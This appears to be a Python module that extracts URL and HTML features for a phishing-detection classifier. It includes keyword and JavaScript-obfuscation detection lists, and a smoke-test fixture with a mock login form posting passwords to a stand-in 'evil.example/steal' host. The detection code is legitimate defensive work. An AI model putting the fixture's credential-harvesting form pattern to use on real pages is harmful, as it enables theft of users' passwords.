"""Deterministic URL + HTML/DOM feature extraction and visible-text cleaning.

This is the single shared path used by training, serving, and explanations, so
the features a model is trained on are exactly the features it sees at inference
and the ones SHAP/LIME perturb.

``extract(url, html)`` returns::

    {
        "text":           "<cleaned visible text, URL prefixed>",
        "features":       {name: float, ...},   # keyed, human-inspectable
        "feature_vector": [float, ...],          # ordered by FEATURE_NAMES
    }
"""

from __future__ import annotations

import math
import re
from collections import Counter
from urllib.parse import urlparse

import numpy as np

try:  # BeautifulSoup is optional at import time so features can be introspected
    from bs4 import BeautifulSoup
except Exception:  # pragma: no cover - only hit if bs4 missing
    BeautifulSoup = None  # type: ignore

try:
    import tldextract

    _TLD = tldextract.TLDExtract(suffix_list_urls=())  # offline, no network
except Exception:  # pragma: no cover
    tldextract = None  # type: ignore
    _TLD = None

# --------------------------------------------------------------------------- #
# Feature schema (order matters - it defines the numeric vector layout)
# --------------------------------------------------------------------------- #
FEATURE_NAMES: list[str] = [
    # URL features
    "url_length",
    "host_length",
    "path_length",
    "num_dots",
    "num_hyphens",
    "num_at",
    "digit_ratio",
    "num_subdomains",
    "is_https",
    "has_ip",
    "is_punycode",
    "num_query_params",
    "url_entropy",
    "suspicious_token_count",
    "tld_length",
    # HTML / DOM features
    "num_forms",
    "num_password_inputs",
    "num_inputs",
    "num_links",
    "num_external_links",
    "num_internal_links",
    "ext_link_ratio",
    "num_iframes",
    "num_scripts",
    "num_external_scripts",
    "num_hidden_elements",
    "has_favicon",
    "title_length",
    "has_meta_refresh",
    "num_images",
    "num_external_forms",
    "obfuscation_hits",
    "text_length",
]

# Human-readable labels used when surfacing a feature in an explanation.
FEATURE_DESCRIPTIONS: dict[str, str] = {
    "url_length": "URL length",
    "host_length": "hostname length",
    "path_length": "URL path length",
    "num_dots": "dots in URL",
    "num_hyphens": "hyphens in URL",
    "num_at": "'@' symbols in URL",
    "digit_ratio": "digit ratio in URL",
    "num_subdomains": "number of subdomains",
    "is_https": "uses HTTPS",
    "has_ip": "IP address as host",
    "is_punycode": "punycode (xn--) host",
    "num_query_params": "URL query parameters",
    "url_entropy": "URL character entropy",
    "suspicious_token_count": "suspicious keywords in URL",
    "tld_length": "top-level-domain length",
    "num_forms": "HTML forms",
    "num_password_inputs": "password input fields",
    "num_inputs": "input fields",
    "num_links": "hyperlinks",
    "num_external_links": "external hyperlinks",
    "num_internal_links": "internal hyperlinks",
    "ext_link_ratio": "external-link ratio",
    "num_iframes": "iframes",
    "num_scripts": "script tags",
    "num_external_scripts": "external scripts",
    "num_hidden_elements": "hidden elements",
    "has_favicon": "has favicon",
    "title_length": "page title length",
    "has_meta_refresh": "meta-refresh redirect",
    "num_images": "images",
    "num_external_forms": "forms posting off-domain",
    "obfuscation_hits": "JS obfuscation cues",
    "text_length": "visible text length",
}

NUM_FEATURES = len(FEATURE_NAMES)

SUSPICIOUS_TOKENS = (
    "login", "signin", "verify", "secure", "account", "update", "bank",
    "confirm", "password", "webscr", "ebayisapi", "paypal", "wallet",
    "billing", "invoice", "bonus", "gift", "unlock", "suspend",
)

OBFUSCATION_CUES = (
    "eval(", "unescape(", "atob(", "fromcharcode", "document.write(",
    "escape(", "\\x", "String.fromCharCode",
)

_IP_RE = re.compile(r"^\d{1,3}(?:\.\d{1,3}){3}$")
_WS_RE = re.compile(r"\s+")

# Keep text small; the transformer truncates to a token limit anyway.
_TEXT_MAX_CHARS = 8_000


def _shannon_entropy(s: str) -> float:
    if not s:
        return 0.0
    counts = Counter(s)
    n = len(s)
    return -sum((c / n) * math.log2(c / n) for c in counts.values())


def _registered_domain(host: str) -> str:
    if not host:
        return ""
    if _TLD is not None:
        ext = _TLD(host)
        if ext.domain and ext.suffix:
            return f"{ext.domain}.{ext.suffix}".lower()
        return (ext.domain or host).lower()
    # Fallback: last two labels
    parts = host.split(".")
    return ".".join(parts[-2:]).lower() if len(parts) >= 2 else host.lower()


def _tld(host: str) -> str:
    if _TLD is not None:
        return (_TLD(host).suffix or "").lower()
    parts = host.split(".")
    return parts[-1].lower() if len(parts) >= 2 else ""


def extract_url_features(url: str) -> dict[str, float]:
    url = url or ""
    parsed = urlparse(url if "://" in url else f"http://{url}")
    host = (parsed.hostname or "").lower()
    path = parsed.path or ""
    query = parsed.query or ""
    digits = sum(c.isdigit() for c in url)
    lower_url = url.lower()

    return {
        "url_length": float(len(url)),
        "host_length": float(len(host)),
        "path_length": float(len(path)),
        "num_dots": float(url.count(".")),
        "num_hyphens": float(url.count("-")),
        "num_at": float(url.count("@")),
        "digit_ratio": float(digits / len(url)) if url else 0.0,
        "num_subdomains": float(max(0, host.count(".") - 1)),
        "is_https": 1.0 if parsed.scheme == "https" else 0.0,
        "has_ip": 1.0 if _IP_RE.match(host) else 0.0,
        "is_punycode": 1.0 if "xn--" in host else 0.0,
        "num_query_params": float(len([p for p in query.split("&") if p])),
        "url_entropy": _shannon_entropy(url),
        "suspicious_token_count": float(
            sum(tok in lower_url for tok in SUSPICIOUS_TOKENS)
        ),
        "tld_length": float(len(_tld(host))),
    }


def _empty_html_features() -> dict[str, float]:
    return {
        "num_forms": 0.0,
        "num_password_inputs": 0.0,
        "num_inputs": 0.0,
        "num_links": 0.0,
        "num_external_links": 0.0,
        "num_internal_links": 0.0,
        "ext_link_ratio": 0.0,
        "num_iframes": 0.0,
        "num_scripts": 0.0,
        "num_external_scripts": 0.0,
        "num_hidden_elements": 0.0,
        "has_favicon": 0.0,
        "title_length": 0.0,
        "has_meta_refresh": 0.0,
        "num_images": 0.0,
        "num_external_forms": 0.0,
        "obfuscation_hits": 0.0,
        "text_length": 0.0,
    }


def _host_of(href: str) -> str:
    try:
        return (urlparse(href).hostname or "").lower()
    except Exception:
        return ""


def extract_html_features(html: str, base_url: str) -> tuple[dict[str, float], str]:
    """Return (feature_dict, cleaned_visible_text)."""
    feats = _empty_html_features()
    if not html:
        return feats, ""

    if BeautifulSoup is None:
        # No parser available: still return the raw text as a fallback.
        text = _WS_RE.sub(" ", re.sub(r"<[^>]+>", " ", html)).strip()
        feats["text_length"] = float(len(text))
        return feats, text[:_TEXT_MAX_CHARS]

    try:
        soup = BeautifulSoup(html, "lxml")
    except Exception:
        soup = BeautifulSoup(html, "html.parser")

    base_domain = _registered_domain(_host_of(base_url))

    forms = soup.find_all("form")
    inputs = soup.find_all("input")
    links = soup.find_all("a", href=True)
    scripts = soup.find_all("script")
    iframes = soup.find_all("iframe")
    images = soup.find_all("img")

    ext_links = int_links = 0
    for a in links:
        href = a.get("href", "").strip()
        if not href or href.startswith("#") or href.lower().startswith("javascript:"):
            int_links += 1
            continue
        host = _host_of(href)
        if not host:  # relative link
            int_links += 1
        elif _registered_domain(host) != base_domain:
            ext_links += 1
        else:
            int_links += 1

    ext_forms = 0
    for f in forms:
        action = (f.get("action") or "").strip()
        host = _host_of(action)
        if host and _registered_domain(host) != base_domain:
            ext_forms += 1

    ext_scripts = 0
    for s in scripts:
        src = (s.get("src") or "").strip()
        host = _host_of(src)
        if host and _registered_domain(host) != base_domain:
            ext_scripts += 1

    password_inputs = sum(
        1 for i in inputs if (i.get("type") or "").lower() == "password"
    )

    hidden = 0
    for el in soup.find_all(True):
        style = (el.get("style") or "").lower()
        if (
            (el.get("type") or "").lower() == "hidden"
            or el.get("hidden") is not None
            or "display:none" in style.replace(" ", "")
            or "visibility:hidden" in style.replace(" ", "")
        ):
            hidden += 1

    has_favicon = 0.0
    for link in soup.find_all("link"):
        rel = " ".join(link.get("rel", []) or []).lower()
        if "icon" in rel:
            has_favicon = 1.0
            break

    has_meta_refresh = 0.0
    for meta in soup.find_all("meta"):
        if (meta.get("http-equiv") or "").lower() == "refresh":
            has_meta_refresh = 1.0
            break

    title = soup.title.string if soup.title and soup.title.string else ""

    html_lower = html.lower()
    obfuscation = sum(html_lower.count(cue.lower()) for cue in OBFUSCATION_CUES)

    # Visible text: drop script/style, collapse whitespace.
    for tag in soup(["script", "style", "noscript", "template"]):
        tag.decompose()
    text = _WS_RE.sub(" ", soup.get_text(separator=" ")).strip()

    total_links = ext_links + int_links
    feats.update(
        {
            "num_forms": float(len(forms)),
            "num_password_inputs": float(password_inputs),
            "num_inputs": float(len(inputs)),
            "num_links": float(total_links),
            "num_external_links": float(ext_links),
            "num_internal_links": float(int_links),
            "ext_link_ratio": float(ext_links / total_links) if total_links else 0.0,
            "num_iframes": float(len(iframes)),
            "num_scripts": float(len(scripts)),
            "num_external_scripts": float(ext_scripts),
            "num_hidden_elements": float(hidden),
            "has_favicon": has_favicon,
            "title_length": float(len(title)),
            "has_meta_refresh": has_meta_refresh,
            "num_images": float(len(images)),
            "num_external_forms": float(ext_forms),
            "obfuscation_hits": float(obfuscation),
            "text_length": float(len(text)),
        }
    )
    return feats, text[:_TEXT_MAX_CHARS]


def build_text(url: str, visible_text: str) -> str:
    """Combine URL and visible text into the single transformer input string."""
    url = (url or "").strip()
    visible_text = (visible_text or "").strip()
    return f"URL: {url}\n{visible_text}".strip()


def features_to_vector(features: dict[str, float]) -> list[float]:
    return [float(features.get(name, 0.0)) for name in FEATURE_NAMES]


def extract(url: str, html: str) -> dict:
    """Full extraction: returns text, keyed features, and ordered vector."""
    url_feats = extract_url_features(url or "")
    html_feats, visible_text = extract_html_features(html or "", url or "")
    features = {**url_feats, **html_feats}
    text = build_text(url, visible_text)
    return {
        "text": text,
        "visible_text": visible_text,
        "features": features,
        "feature_vector": features_to_vector(features),
    }


def extract_vector(url: str, html: str) -> np.ndarray:
    return np.asarray(extract(url, html)["feature_vector"], dtype=np.float32)


if __name__ == "__main__":  # tiny manual smoke test
    sample_html = (
        "<html><head><title>Verify your account</title>"
        "<link rel='icon' href='/favicon.ico'></head>"
        "<body><h1>Please login</h1>"
        "<form action='http://evil.example/steal'>"
        "<input type='password' name='pw'></form>"
        "<a href='http://other.example'>x</a>"
        "<script>eval(atob('...'))</script></body></html>"
    )
    out = extract("http://paypal.secure-login.evil.example/verify?id=1", sample_html)
    print("text:", out["text"][:120])
    for k, v in out["features"].items():
        print(f"  {k:24s} {v}")
